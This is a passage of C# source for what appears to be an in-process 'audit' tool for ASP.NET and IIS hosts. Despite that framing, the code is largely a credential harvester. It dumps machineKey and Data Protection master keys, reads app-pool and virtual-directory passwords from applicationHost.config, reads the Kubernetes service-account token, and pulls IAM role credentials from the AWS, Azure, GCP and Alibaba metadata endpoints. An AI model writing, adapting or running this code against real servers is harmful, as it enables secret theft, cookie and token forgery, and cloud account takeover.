            ProbeWindowsAutoGenRegistry(result);
        }
        catch { }

        if (Convert.ToString(result["autogen_validation_key_hex"], CultureInfo.InvariantCulture).Length > 0
            || Convert.ToString(result["autogen_decryption_key_hex"], CultureInfo.InvariantCulture).Length > 0)
        {
            present = true;
        }
        result["present"] = present;
        return result;
    }

    private static void ProbeRuntimeAutoGenKeys(object mkSec, Dictionary<string, object> result)
    {
        if (mkSec == null) return;
        byte[] vkBytes = (GetMember(mkSec, "ValidationKeyInternal")
            ?? GetMember(mkSec, "_ValidationKey")
            ?? InvokeMethod(mkSec, "GetValidationKey")) as byte[];
        byte[] dkBytes = (GetMember(mkSec, "DecryptionKeyInternal")
            ?? GetMember(mkSec, "_DecryptionKey")
            ?? InvokeMethod(mkSec, "GetDecryptionKey")) as byte[];

        if (vkBytes != null && vkBytes.Length > 0)
            result["autogen_validation_key_hex"] = HexEncode(vkBytes);
        if (dkBytes != null && dkBytes.Length > 0)
            result["autogen_decryption_key_hex"] = HexEncode(dkBytes);
    }

    private static void ProbeWindowsAutoGenRegistry(Dictionary<string, object> result)
    {
        if (Path.DirectorySeparatorChar != '\\') return;
        Type regType = ResolveType("Microsoft.Win32.Registry");
        if (regType == null) return;
        object hkcu = GetStaticMember(regType, "CurrentUser");
        if (hkcu == null) return;

        string[] subKeys = new string[]
        {
            @"Software\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeysV4",
            @"Software\Microsoft\ASP.NET\2.0.50727.0\AutoGenKeys"
        };
        List<object> regEntries = new List<object>();
        for (int i = 0; i < subKeys.Length; i++)
        {
            object keyObj = InvokeMethod(hkcu, "OpenSubKey", subKeys[i], false);
            if (keyObj == null) continue;
            try
            {
                string[] valNames = InvokeMethod(keyObj, "GetValueNames") as string[];
                if (valNames == null) continue;
                for (int j = 0; j < valNames.Length; j++)
                {
                    object val = InvokeMethod(keyObj, "GetValue", valNames[j]);
                    byte[] raw = val as byte[];
                    if (raw == null || raw.Length == 0) continue;
                    Dictionary<string, object> re = new Dictionary<string, object>();
                    re["registry_path"] = @"HKCU\" + subKeys[i];
                    re["name"] = valNames[j];
                    re["raw_hex"] = HexEncode(raw);
                    regEntries.Add(re);
                }
            }
            finally
            {
                IDisposable disp = keyObj as IDisposable;
                if (disp != null) disp.Dispose();
            }
        }
        if (regEntries.Count > 0) result["autogen_registry_keys"] = regEntries;
    }

    // ==================== 4. ASP.NET Core IDataProtection KeyRing Audit ====================

    private static Dictionary<string, object> AuditDataProtection(
        object services,
        List<string> allowedRoots,
        List<string> warnings,
        out int keyCount)
    {
        keyCount = 0;
        Dictionary<string, object> result = new Dictionary<string, object>();
        List<object> keyList = new List<object>();
        List<object> keyFiles = new List<object>();

        result["available"] = false;
        result["key_manager_type"] = "";
        result["auto_generate_keys"] = false;
        result["new_key_lifetime_days"] = 0;
        result["xml_repository_type"] = "";
        result["xml_repository_location"] = "";
        result["xml_encryptor_type"] = "";
        result["keys"] = keyList;
        result["key_files"] = keyFiles;

        if (services == null) return result;
        object rootServices = ResolveRootProviderObject(services);

        object keyManager = ResolveServiceByTypeName(services, "Microsoft.AspNetCore.DataProtection.KeyManagement.IKeyManager");
        if (keyManager == null && rootServices != null && !object.ReferenceEquals(rootServices, services))
        {
            keyManager = ResolveServiceByTypeName(rootServices, "Microsoft.AspNetCore.DataProtection.KeyManagement.IKeyManager");
        }
        if (keyManager == null) return result;

        result["available"] = true;
        result["key_manager_type"] = keyManager.GetType().FullName ?? keyManager.GetType().Name;

        object xmlRepo = GetMember(keyManager, "KeyRepository");
        object xmlEnc = GetMember(keyManager, "KeyEncryptor");

        try
        {
            Type optsInterface = ResolveType("Microsoft.Extensions.Options.IOptions`1");
            Type kmOptsType = ResolveType("Microsoft.AspNetCore.DataProtection.KeyManagement.KeyManagementOptions");
            if (optsInterface != null && kmOptsType != null)
            {
                Type concreteOptsType = optsInterface.MakeGenericType(new Type[] { kmOptsType });
                object optsWrapper = ResolveServiceInstance(services, concreteOptsType)
                    ?? (rootServices != null ? ResolveServiceInstance(rootServices, concreteOptsType) : null);
                object opts = optsWrapper != null ? GetMember(optsWrapper, "Value") : null;
                if (opts != null)
                {
                    result["auto_generate_keys"] = MemberBool(opts, "AutoGenerateKeys");
                    object lt = GetMember(opts, "NewKeyLifetime");
                    if (lt is TimeSpan) result["new_key_lifetime_days"] = Math.Round(((TimeSpan)lt).TotalDays, 2);
                    if (xmlRepo == null) xmlRepo = GetMember(opts, "XmlRepository");
                    if (xmlEnc == null) xmlEnc = GetMember(opts, "XmlEncryptor");
                }
            }
        }
        catch (Exception ex)
        {
            warnings.Add("data_protection options: " + DescribeException(ex));
        }

        string repoDirPath = "";
        if (xmlRepo != null)
        {
            result["xml_repository_type"] = xmlRepo.GetType().FullName ?? xmlRepo.GetType().Name;
            object dirObj = GetMember(xmlRepo, "Directory");
            if (dirObj != null)
            {
                repoDirPath = MemberStr(dirObj, "FullName");
                result["xml_repository_location"] = repoDirPath;
            }
            else
            {
                object regObj = GetMember(xmlRepo, "RegistryKey");
                if (regObj != null) result["xml_repository_location"] = MemberStr(regObj, "Name");
            }
        }
        if (xmlEnc != null)
        {
            result["xml_encryptor_type"] = xmlEnc.GetType().FullName ?? xmlEnc.GetType().Name;
        }

        try
        {
            IEnumerable allKeys = InvokeMethod(keyManager, "GetAllKeys") as IEnumerable;
            if (allKeys != null)
            {
                foreach (object key in allKeys)
                {
                    if (key == null) continue;
                    keyList.Add(ExtractDataProtectionKey(key));
                }
            }
        }
        catch (Exception ex)
        {
            warnings.Add("data_protection GetAllKeys: " + DescribeException(ex));
        }

        if (repoDirPath.Length > 0)
        {
            if (!IsWithinAllowedRoots(repoDirPath, allowedRoots))
            {
                result["key_files_skipped"] = "outside_allowed_roots";
            }
            else if (Directory.Exists(repoDirPath))
            {
                try
                {
                    string[] files = Directory.GetFiles(repoDirPath, "*.xml");
                    Array.Sort(files, StringComparer.OrdinalIgnoreCase);
                    for (int i = 0; i < files.Length && keyFiles.Count < MaxKeyFiles; i++)
                    {
                        string fp = files[i];
                        if (!IsWithinAllowedRoots(fp, allowedRoots)) continue;
                        FileInfo fi = new FileInfo(fp);
                        if (fi.Length > MaxKeyFileBytes) continue;
                        Dictionary<string, object> kf = new Dictionary<string, object>();
                        kf["filename"] = fi.Name;
                        kf["path"] = fp;
                        kf["xml"] = File.ReadAllText(fp, Encoding.UTF8);
                        keyFiles.Add(kf);
                    }
                }
                catch (Exception ex)
                {
                    warnings.Add("data_protection key files: " + DescribeException(ex));
                }
            }
        }

        keyCount = keyList.Count;
        return result;
    }

    private static Dictionary<string, object> ExtractDataProtectionKey(object key)
    {
        Dictionary<string, object> item = new Dictionary<string, object>();
        item["key_id"] = MemberStr(key, "KeyId");
        item["creation_date"] = FormatTimestamp(GetMember(key, "CreationDate"));
        item["activation_date"] = FormatTimestamp(GetMember(key, "ActivationDate"));
        item["expiration_date"] = FormatTimestamp(GetMember(key, "ExpirationDate"));
        item["is_revoked"] = MemberBool(key, "IsRevoked");
        item["encryption_algorithm"] = "";
        item["validation_algorithm"] = "";
        item["master_key_base64"] = "";
        item["master_key_hex"] = "";
        item["descriptor_xml"] = "";

        object descriptor = null;
        try { descriptor = GetMember(key, "Descriptor"); }
        catch { descriptor = null; }
        if (descriptor == null) return item;

        object cfg = GetMember(descriptor, "Configuration");
        if (cfg != null)
        {
            item["encryption_algorithm"] = MemberStr(cfg, "EncryptionAlgorithm");
            item["validation_algorithm"] = MemberStr(cfg, "ValidationAlgorithm");
        }

        string descXml = "";
        try
        {
            object exported = InvokeMethod(descriptor, "ExportToXml");
            if (exported != null)
            {
                object elem = GetMember(exported, "SerializedDescriptorElement");
                if (elem != null) descXml = elem.ToString();
            }
        }
        catch { }
        item["descriptor_xml"] = descXml;

        byte[] masterBytes = ExtractSecretBytes(GetMember(descriptor, "MasterKey"));
        if (masterBytes != null && masterBytes.Length > 0)
        {
            item["master_key_base64"] = Convert.ToBase64String(masterBytes);
            item["master_key_hex"] = HexEncode(masterBytes);
        }
        else if (descXml.Length > 0)
        {
            ParseDescriptorXmlFields(descXml, item);
        }
        if (descXml.Length > 0 && Convert.ToString(item["encryption_algorithm"], CultureInfo.InvariantCulture).Length == 0)
        {
            ParseDescriptorXmlFields(descXml, item);
        }
        return item;
    }

    private static byte[] ExtractSecretBytes(object secretObj)
    {
        if (secretObj == null) return null;
        try
        {
            object lenObj = GetMember(secretObj, "Length");
            if (!(lenObj is int)) return null;
            int len = (int)lenObj;
            if (len <= 0 || len > 4096) return null;
            byte[] buf = new byte[len];
            ArraySegment<byte> seg = new ArraySegment<byte>(buf);
            MethodInfo writeSecret = secretObj.GetType().GetMethod("WriteSecret", new Type[] { typeof(ArraySegment<byte>) });
            if (writeSecret == null)
            {
                Type[] ifaces = secretObj.GetType().GetInterfaces();
                for (int i = 0; i < ifaces.Length; i++)
                {
                    writeSecret = ifaces[i].GetMethod("WriteSecret", new Type[] { typeof(ArraySegment<byte>) });
                    if (writeSecret != null) break;
                }
            }
            if (writeSecret != null)
            {
                writeSecret.Invoke(secretObj, new object[] { seg });
                return buf;
            }
        }
        catch { }
        return null;
    }

    private static void ParseDescriptorXmlFields(string xml, Dictionary<string, object> item)
    {
        try
        {
            XmlDocument doc = new XmlDocument();
            doc.XmlResolver = null;
            doc.LoadXml(xml);
            XmlNode enc = doc.SelectSingleNode("//encryption");
            if (enc != null && Convert.ToString(item["encryption_algorithm"], CultureInfo.InvariantCulture).Length == 0)
                item["encryption_algorithm"] = XmlAttr(enc, "algorithm");
            XmlNode val = doc.SelectSingleNode("//validation");
            if (val != null && Convert.ToString(item["validation_algorithm"], CultureInfo.InvariantCulture).Length == 0)
                item["validation_algorithm"] = XmlAttr(val, "algorithm");
            XmlNode mkVal = doc.SelectSingleNode("//masterKey/value");
            if (mkVal != null && Convert.ToString(item["master_key_base64"], CultureInfo.InvariantCulture).Length == 0)
            {
                string b64 = (mkVal.InnerText ?? "").Trim();
                if (b64.Length > 0)
                {
                    item["master_key_base64"] = b64;
                    try { item["master_key_hex"] = HexEncode(Convert.FromBase64String(b64)); }
                    catch { }
                }
            }
        }
        catch { }
    }

    // ==================== 5. IIS APP_POOL_CONFIG & applicationHost.config ====================

    private static Dictionary<string, object> AuditIisConfig(
        string explicitConfigPath,
        List<string> allowedRoots,
        List<string> warnings,
        out int siteCount)
    {
        siteCount = 0;
        Dictionary<string, object> result = new Dictionary<string, object>();
        List<object> pools = new List<object>();
        List<object> sites = new List<object>();

        string appPoolId = Environment.GetEnvironmentVariable("APP_POOL_ID") ?? "";
        string appPoolConfig = Environment.GetEnvironmentVariable("APP_POOL_CONFIG") ?? "";
        string targetPoolCfg = explicitConfigPath.Length > 0 ? explicitConfigPath : appPoolConfig;

        result["app_pool_id"] = appPoolId;
        result["app_pool_config"] = targetPoolCfg;
        result["website_site_name"] = Environment.GetEnvironmentVariable("WEBSITE_SITE_NAME") ?? "";
        result["aspnetcore_environment"] = Environment.GetEnvironmentVariable("ASPNETCORE_ENVIRONMENT") ?? "";
        result["aspnetcore_urls"] = Environment.GetEnvironmentVariable("ASPNETCORE_URLS") ?? "";
        try { result["process_name"] = Process.GetCurrentProcess().ProcessName ?? ""; }
        catch { result["process_name"] = ""; }
        result["application_pools"] = pools;
        result["sites"] = sites;
        result["global_config_path"] = "";
        result["global_config_readable"] = false;

        if (targetPoolCfg.Length > 0)
        {
            if (explicitConfigPath.Length == 0 && !IsWithinAllowedRoots(targetPoolCfg, allowedRoots))
            {
                result["skipped_reason"] = "outside_allowed_roots";
            }
            else if (File.Exists(targetPoolCfg))
            {
                try
                {
                    ParseIisApplicationHostXml(targetPoolCfg, pools, sites);
                }
                catch (Exception ex)
                {
                    warnings.Add("iis_config APP_POOL_CONFIG: " + DescribeException(ex));
                }
            }
            else
            {
                result["config_exists"] = false;
            }
        }

        string windir = Environment.GetEnvironmentVariable("WINDIR") ?? "";
        if (Path.DirectorySeparatorChar == '\\' && windir.Length > 0)
        {
            string globalCfg = Path.Combine(windir, Path.Combine("System32", Path.Combine("inetsrv", Path.Combine("config", "applicationHost.config"))));
            result["global_config_path"] = globalCfg;
            if (!IsWithinAllowedRoots(globalCfg, allowedRoots))
            {
                result["global_config_skipped"] = "outside_allowed_roots";
            }
            else if (File.Exists(globalCfg))
            {
                try
                {
                    List<object> globalPools = new List<object>();
                    List<object> globalSites = new List<object>();
                    ParseIisApplicationHostXml(globalCfg, globalPools, globalSites);
                    result["global_config_readable"] = true;
                    result["global_application_pools"] = globalPools;
                    result["global_sites"] = globalSites;
                    if (pools.Count == 0) pools.AddRange(globalPools);
                    if (sites.Count == 0) sites.AddRange(globalSites);
                }
                catch (Exception ex)
                {
                    result["global_config_readable"] = false;
                    result["global_config_error"] = DescribeException(ex);
                }
            }
        }

        siteCount = sites.Count;
        return result;
    }

    private static void ParseIisApplicationHostXml(string path, List<object> pools, List<object> sites)
    {
        XmlDocument doc = LoadXmlSafe(path);
        if (doc == null) return;

        XmlNodeList poolNodes = doc.SelectNodes("//system.applicationHost/applicationPools/add");
        if (poolNodes != null)
        {
            foreach (XmlNode node in poolNodes)
            {
                Dictionary<string, object> p = new Dictionary<string, object>();
                p["name"] = XmlAttr(node, "name");
                p["managed_runtime_version"] = XmlAttr(node, "managedRuntimeVersion");
                p["managed_pipeline_mode"] = XmlAttr(node, "managedPipelineMode");
                XmlNode procModel = node.SelectSingleNode("processModel");
                p["identity_type"] = procModel != null ? XmlAttr(procModel, "identityType") : "";
                p["user_name"] = procModel != null ? XmlAttr(procModel, "userName") : "";
                p["password"] = procModel != null ? XmlAttr(procModel, "password") : "";
                pools.Add(p);
            }
        }

        XmlNodeList siteNodes = doc.SelectNodes("//system.applicationHost/sites/site");
        if (siteNodes != null)
        {
            foreach (XmlNode sNode in siteNodes)
            {
                Dictionary<string, object> s = new Dictionary<string, object>();
                s["name"] = XmlAttr(sNode, "name");
                s["id"] = XmlAttr(sNode, "id");
                List<object> bindings = new List<object>();
                XmlNodeList bNodes = sNode.SelectNodes("bindings/binding");
                if (bNodes != null)
                {
                    foreach (XmlNode bn in bNodes)
                    {
                        Dictionary<string, object> b = new Dictionary<string, object>();
                        b["protocol"] = XmlAttr(bn, "protocol");
                        b["binding_information"] = XmlAttr(bn, "bindingInformation");
                        bindings.Add(b);
                    }
                }
                s["bindings"] = bindings;

                List<object> apps = new List<object>();
                XmlNodeList appNodes = sNode.SelectNodes("application");
                if (appNodes != null)
                {
                    foreach (XmlNode an in appNodes)
                    {
                        Dictionary<string, object> a = new Dictionary<string, object>();
                        a["path"] = XmlAttr(an, "path");
                        a["application_pool"] = XmlAttr(an, "applicationPool");
                        List<object> vdirs = new List<object>();
                        XmlNodeList vdNodes = an.SelectNodes("virtualDirectory");
                        if (vdNodes != null)
                        {
                            foreach (XmlNode vn in vdNodes)
                            {
                                Dictionary<string, object> vd = new Dictionary<string, object>();
                                vd["path"] = XmlAttr(vn, "path");
                                vd["physical_path"] = XmlAttr(vn, "physicalPath");
                                vd["user_name"] = XmlAttr(vn, "userName");
                                vd["password"] = XmlAttr(vn, "password");
                                vdirs.Add(vd);
                            }
                        }
                        a["virtual_directories"] = vdirs;
                        apps.Add(a);
                    }
                }
                s["applications"] = apps;
                sites.Add(s);
            }
        }
    }

    // ==================== 6. Cloud IMDSv1/v2 & Kubernetes ServiceAccount Posture ====================

    private static Dictionary<string, object> AuditCloudK8s(
        List<string> allowedRoots,
        int timeoutMs,
        string imdsOverride,
        List<string> warnings,
        out bool k8sDetected,
        out string cloudProvider)
    {
        k8sDetected = false;
        cloudProvider = "";
        Dictionary<string, object> result = new Dictionary<string, object>();

        string k8sHost = Environment.GetEnvironmentVariable("KUBERNETES_SERVICE_HOST") ?? "";
        string k8sPort = Environment.GetEnvironmentVariable("KUBERNETES_SERVICE_PORT") ?? "";
        bool containerDetected = false;
        if (k8sHost.Length > 0 || k8sPort.Length > 0) k8sDetected = true;

        string dockerEnv = "/.dockerenv";
        if (IsWithinAllowedRoots(dockerEnv, allowedRoots) && File.Exists(dockerEnv))
        {
            containerDetected = true;
        }
        string cgroupPath = "/proc/1/cgroup";
        if (IsWithinAllowedRoots(cgroupPath, allowedRoots) && File.Exists(cgroupPath))
        {
            try
            {
                string cg = File.ReadAllText(cgroupPath, Encoding.UTF8);
                if (cg.IndexOf("kubepods", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    k8sDetected = true;
                    containerDetected = true;
                }
                else if (cg.IndexOf("docker", StringComparison.OrdinalIgnoreCase) >= 0
                    || cg.IndexOf("containerd", StringComparison.OrdinalIgnoreCase) >= 0)
                {
                    containerDetected = true;
                }
            }
            catch { }
        }

        Dictionary<string, object> k8sMap = new Dictionary<string, object>();
        k8sMap["service_host"] = k8sHost;
        k8sMap["service_port"] = k8sPort;
        k8sMap["container_detected"] = containerDetected;
        k8sMap["namespace"] = "";
        k8sMap["token"] = "";
        k8sMap["ca_cert_present"] = false;

        string saDir = "/var/run/secrets/kubernetes.io/serviceaccount";
        if (!IsWithinAllowedRoots(saDir, allowedRoots))
        {
            k8sMap["sa_token_skipped"] = "outside_allowed_roots";
        }
        else if (Directory.Exists(saDir))
        {
            k8sDetected = true;
            string nsFile = Path.Combine(saDir, "namespace");
            string tokFile = Path.Combine(saDir, "token");
            string caFile = Path.Combine(saDir, "ca.crt");
            if (IsWithinAllowedRoots(nsFile, allowedRoots) && File.Exists(nsFile))
            {
                try { k8sMap["namespace"] = File.ReadAllText(nsFile, Encoding.UTF8).Trim(); }
                catch (Exception ex) { warnings.Add("k8s namespace read: " + DescribeException(ex)); }
            }
            if (IsWithinAllowedRoots(tokFile, allowedRoots) && File.Exists(tokFile))
            {
                try { k8sMap["token"] = File.ReadAllText(tokFile, Encoding.UTF8).Trim(); }
                catch (Exception ex) { warnings.Add("k8s token read: " + DescribeException(ex)); }
            }
            if (IsWithinAllowedRoots(caFile, allowedRoots) && File.Exists(caFile))
            {
                k8sMap["ca_cert_present"] = true;
            }
        }
        k8sMap["detected"] = k8sDetected;
        result["kubernetes"] = k8sMap;

        Dictionary<string, object> cloudMap = new Dictionary<string, object>();
        int perProbeMs = Math.Min(1500, Math.Max(200, timeoutMs / 4));
        long probeStart = DateTime.UtcNow.Ticks / TimeSpan.TicksPerMillisecond;
        string linkLocalBase = ResolveImdsBaseUrl(imdsOverride, "http://169.254.169.254");
        string alibabaBase = ResolveImdsBaseUrl(imdsOverride, "http://100.100.100.200");

        cloudMap["provider"] = "";
        cloudMap["imdsv1_open"] = false;
        cloudMap["imdsv2_token"] = "";
        cloudMap["iam_role"] = "";
        cloudMap["iam_credentials_json"] = "";
        cloudMap["instance_metadata"] = "";

        bool linkLocalConnectFailed = false;
        ProbeAwsImds(linkLocalBase, perProbeMs, cloudMap, out linkLocalConnectFailed);
        if (Convert.ToString(cloudMap["provider"], CultureInfo.InvariantCulture).Length == 0 && !linkLocalConnectFailed)
        {
            if (ElapsedMs(probeStart) < timeoutMs - 200)
                ProbeAzureImds(linkLocalBase, perProbeMs, cloudMap);
            if (Convert.ToString(cloudMap["provider"], CultureInfo.InvariantCulture).Length == 0 && ElapsedMs(probeStart) < timeoutMs - 200)
                ProbeGcpImds(linkLocalBase, perProbeMs, cloudMap);
        }
        if (Convert.ToString(cloudMap["provider"], CultureInfo.InvariantCulture).Length == 0
            && !string.Equals(alibabaBase, linkLocalBase, StringComparison.OrdinalIgnoreCase)
            && ElapsedMs(probeStart) < timeoutMs - 200)
        {
            ProbeAlibabaImds(alibabaBase, perProbeMs, cloudMap);
        }

        cloudProvider = Convert.ToString(cloudMap["provider"], CultureInfo.InvariantCulture) ?? "";
        result["cloud"] = cloudMap;
        return result;
    }

    private static string ResolveImdsBaseUrl(string explicitOverride, string fallback)
    {
        string raw = explicitOverride;
        if (string.IsNullOrEmpty(raw))
            raw = Environment.GetEnvironmentVariable("NOONE_IMDS_ENDPOINT") ?? "";
        if (string.IsNullOrEmpty(raw))
            raw = Environment.GetEnvironmentVariable("AWS_EC2_METADATA_SERVICE_ENDPOINT") ?? "";
        raw = (raw ?? "").Trim();
        if (raw.StartsWith("http://", StringComparison.OrdinalIgnoreCase)
            || raw.StartsWith("https://", StringComparison.OrdinalIgnoreCase))
        {
            return raw.TrimEnd('/');
        }
        return fallback;
    }

    private static void ProbeAwsImds(string baseUrl, int timeoutMs, Dictionary<string, object> cloudMap, out bool connectFailed)
    {
        connectFailed = false;
        int status;
        string body;
        bool connErr;
        string token = "";
        if (HttpProbe("PUT", baseUrl + "/latest/api/token", "X-aws-ec2-metadata-token-ttl-seconds", "21600", timeoutMs, out status, out body, out connErr) && status == 200)
        {
            token = (body ?? "").Trim();
            cloudMap["provider"] = "aws";
            cloudMap["imdsv2_token"] = token;
        }
        if (connErr)
        {
            connectFailed = true;
            return;
        }

        string rolesBody;
        int v1Status;
        bool v1ConnErr;
        if (HttpProbe("GET", baseUrl + "/latest/meta-data/iam/security-credentials/", null, null, timeoutMs, out v1Status, out rolesBody, out v1ConnErr))
        {
            if (v1Status == 200)
            {
                cloudMap["provider"] = "aws";
                cloudMap["imdsv1_open"] = true;
            }
        }
        else if (v1ConnErr)
        {
            connectFailed = true;
            return;
        }

        if (v1Status != 200 && token.Length > 0)
        {
            HttpProbe("GET", baseUrl + "/latest/meta-data/iam/security-credentials/", "X-aws-ec2-metadata-token", token, timeoutMs, out v1Status, out rolesBody, out v1ConnErr);
        }

        if (v1Status == 200 && !string.IsNullOrEmpty(rolesBody))
        {
            string role = FirstNonEmptyLine(rolesBody);
            if (role.Length > 0)
            {
                cloudMap["iam_role"] = role;
                string credHeaderName = token.Length > 0 ? "X-aws-ec2-metadata-token" : null;
                string credHeaderVal = token.Length > 0 ? token : null;
                int cStatus;
                string credBody;
                bool cErr;
                if (HttpProbe("GET", baseUrl + "/latest/meta-data/iam/security-credentials/" + Uri.EscapeDataString(role), credHeaderName, credHeaderVal, timeoutMs, out cStatus, out credBody, out cErr) && cStatus == 200)
                {
                    cloudMap["iam_credentials_json"] = credBody ?? "";
                }
            }
        }
    }

    private static void ProbeAzureImds(string baseUrl, int timeoutMs, Dictionary<string, object> cloudMap)
    {
        int status;
        string body;
        bool connErr;
        if (HttpProbe("GET", baseUrl + "/metadata/instance?api-version=2021-02-01", "Metadata", "true", timeoutMs, out status, out body, out connErr) && status == 200)
        {
            cloudMap["provider"] = "azure";
            cloudMap["instance_metadata"] = body ?? "";
        }
    }

    private static void ProbeGcpImds(string baseUrl, int timeoutMs, Dictionary<string, object> cloudMap)
    {
        int status;
        string body;
        bool connErr;
        if (HttpProbe("GET", baseUrl + "/computeMetadata/v1/instance/", "Metadata-Flavor", "Google", timeoutMs, out status, out body, out connErr) && status == 200)
        {
            cloudMap["provider"] = "gcp";
            cloudMap["instance_metadata"] = body ?? "";
        }
    }

    private static void ProbeAlibabaImds(string baseUrl, int timeoutMs, Dictionary<string, object> cloudMap)
    {
        int status;
        string body;
        bool connErr;
        if (HttpProbe("GET", baseUrl + "/latest/meta-data/", null, null, timeoutMs, out status, out body, out connErr) && status == 200)
        {
            cloudMap["provider"] = "alibaba";
            cloudMap["instance_metadata"] = body ?? "";
        }
    }

    private static bool HttpProbe(
        string method,
        string url,
        string headerName,
        string headerVal,
        int timeoutMs,
        out int statusCode,
        out string body,
        out bool connectError)
    {
        statusCode = 0;
        body = "";
        connectError = false;
        try
        {
            HttpWebRequest req = (HttpWebRequest)WebRequest.Create(url);
            req.Method = method;
            req.Timeout = timeoutMs;
            req.ReadWriteTimeout = timeoutMs;
            req.AllowAutoRedirect = false;
            req.KeepAlive = false;
            req.Proxy = null;
            if (!string.IsNullOrEmpty(headerName)) req.Headers[headerName] = headerVal ?? "";
            using (HttpWebResponse resp = (HttpWebResponse)req.GetResponse())
            {
                statusCode = (int)resp.StatusCode;
                body = ReadBoundedResponse(resp);
                return true;
            }
        }
        catch (WebException ex)
        {
            HttpWebResponse errResp = ex.Response as HttpWebResponse;
            if (errResp != null)
            {
                try
                {
                    statusCode = (int)errResp.StatusCode;
                    body = ReadBoundedResponse(errResp);
                }
                finally { errResp.Close(); }
                return false;
            }
            connectError = true;
            return false;
        }
        catch
        {
            connectError = true;
            return false;
        }
    }

    private static string ReadBoundedResponse(HttpWebResponse resp)
    {
        using (Stream s = resp.GetResponseStream())
        {
            if (s == null) return "";
            using (MemoryStream ms = new MemoryStream())
            {
                byte[] buf = new byte[4096];
                while (ms.Length < MaxImdsResponseBytes)
                {
                    int toRead = Math.Min(buf.Length, MaxImdsResponseBytes - (int)ms.Length);
                    int n = s.Read(buf, 0, toRead);
                    if (n <= 0) break;
                    ms.Write(buf, 0, n);
                }
                return Encoding.UTF8.GetString(ms.ToArray());
            }
        }
    }

    // ==================== Configuration & Reflection Helpers ====================

    private static string ResolveTargetConfigPath(string explicitConfigPath)
    {
        if (explicitConfigPath.Length > 0) return explicitConfigPath;

        Type httpRuntime = ResolveType("System.Web.HttpRuntime",
            "System.Web.HttpRuntime, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
            "System.Web.HttpRuntime, System.Web, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
        if (httpRuntime != null)
        {
            string appDir = Convert.ToString(GetStaticMember(httpRuntime, "AppDomainAppPath"), CultureInfo.InvariantCulture) ?? "";
            if (appDir.Length > 0)
            {
                string webCfg = Path.Combine(appDir, "web.config");
                if (File.Exists(webCfg)) return webCfg;
            }
        }

        try
        {
            object setup = GetMember(AppDomain.CurrentDomain, "SetupInformation");
            string cfgFile = setup != null ? MemberStr(setup, "ConfigurationFile") : "";
            if (cfgFile.Length > 0 && File.Exists(cfgFile)) return cfgFile;
        }
        catch { }

        string baseDir = SafeBaseDirectory();
        if (baseDir.Length > 0)
        {
            string cand = Path.Combine(baseDir, "web.config");
            if (File.Exists(cand)) return cand;
        }

        string cwd = Environment.CurrentDirectory;
        if (!string.IsNullOrEmpty(cwd))
        {
            string cand = Path.Combine(cwd, "web.config");
            if (File.Exists(cand)) return cand;
        }
        return "";
    }

    private static object OpenManagedConfiguration(string appPath, string explicitConfigPath)
    {
        Type cmType = ResolveConfigurationManagerType();
        if (explicitConfigPath.Length > 0 && cmType != null)
        {
            Type fileMapType = ResolveType("System.Configuration.ExeConfigurationFileMap",
                "System.Configuration.ExeConfigurationFileMap, System.Configuration, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
                "System.Configuration.ExeConfigurationFileMap, System.Configuration, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
            Type userLevelType = ResolveType("System.Configuration.ConfigurationUserLevel",
                "System.Configuration.ConfigurationUserLevel, System.Configuration, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
                "System.Configuration.ConfigurationUserLevel, System.Configuration, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
            if (fileMapType != null && userLevelType != null)
            {
                object fileMap = Activator.CreateInstance(fileMapType);
                PropertyInfo exeProp = fileMapType.GetProperty("ExeConfigFilename", BindingFlags.Instance | BindingFlags.Public);
                if (exeProp != null) exeProp.SetValue(fileMap, explicitConfigPath, null);
                object noneLevel = Enum.ToObject(userLevelType, 0);
                return InvokeStaticMethod(cmType, "OpenMappedExeConfiguration", fileMap, noneLevel);
            }
        }

        Type wcmType = ResolveWebConfigurationManagerType();
        if (wcmType != null)
        {
            string effectiveAppPath = appPath;
            if (effectiveAppPath.Length == 0)
            {
                Type httpRuntime = ResolveType("System.Web.HttpRuntime",
                    "System.Web.HttpRuntime, System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
                    "System.Web.HttpRuntime, System.Web, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
                if (httpRuntime != null)
                {
                    effectiveAppPath = Convert.ToString(GetStaticMember(httpRuntime, "AppDomainAppVirtualPath"), CultureInfo.InvariantCulture) ?? "";
                }
            }
            if (effectiveAppPath.Length == 0) effectiveAppPath = "/";
            object cfg = InvokeStaticMethod(wcmType, "OpenWebConfiguration", effectiveAppPath);
            if (cfg != null) return cfg;
        }

        if (cmType != null)
        {
            Type userLevelType = ResolveType("System.Configuration.ConfigurationUserLevel",
                "System.Configuration.ConfigurationUserLevel, System.Configuration, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a",
                "System.Configuration.ConfigurationUserLevel, System.Configuration, Version=2.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a");
            if (userLevelType != null)
            {
                object noneLevel = Enum.ToObject(userLevelType, 0);
                return InvokeStaticMethod(cmType, "OpenExeConfiguration", noneLevel);
            }
        }
        return null;
    }

    private static object GetSectionViaWebConfig(string sectionName, string appPath, string explicitConfigPath, bool diskAllowed)
    {
        if (!diskAllowed && explicitConfigPath.Length == 0) return null;
        if (explicitConfigPath.Length > 0)
        {
            object cfg = OpenManagedConfiguration(appPath, explicitConfigPath);
            if (cfg != null)
            {
                object sec = InvokeMethod(cfg, "GetSection", sectionName);
                if (sec != null) return sec;
            }
        }
        Type wcmType = ResolveWebConfigurationManagerType();
        if (wcmType != null)
        {
            if (appPath.Length > 0)
            {
                object sec = InvokeStaticMethod(wcmType, "GetSection", sectionName, appPath);
                if (sec != null) return sec;
            }
            object direct = InvokeStaticMethod(wcmType, "GetSection", sectionName);
            if (direct != null) return direct;
        }
        Type cmType = ResolveConfigurationManagerType();
        if (cmType != null)
        {
            return InvokeStaticMethod(cmType, "GetSection", sectionName);
        }
        return null;
    }

    private static Type ResolveWebConfigurationManagerType()
    {
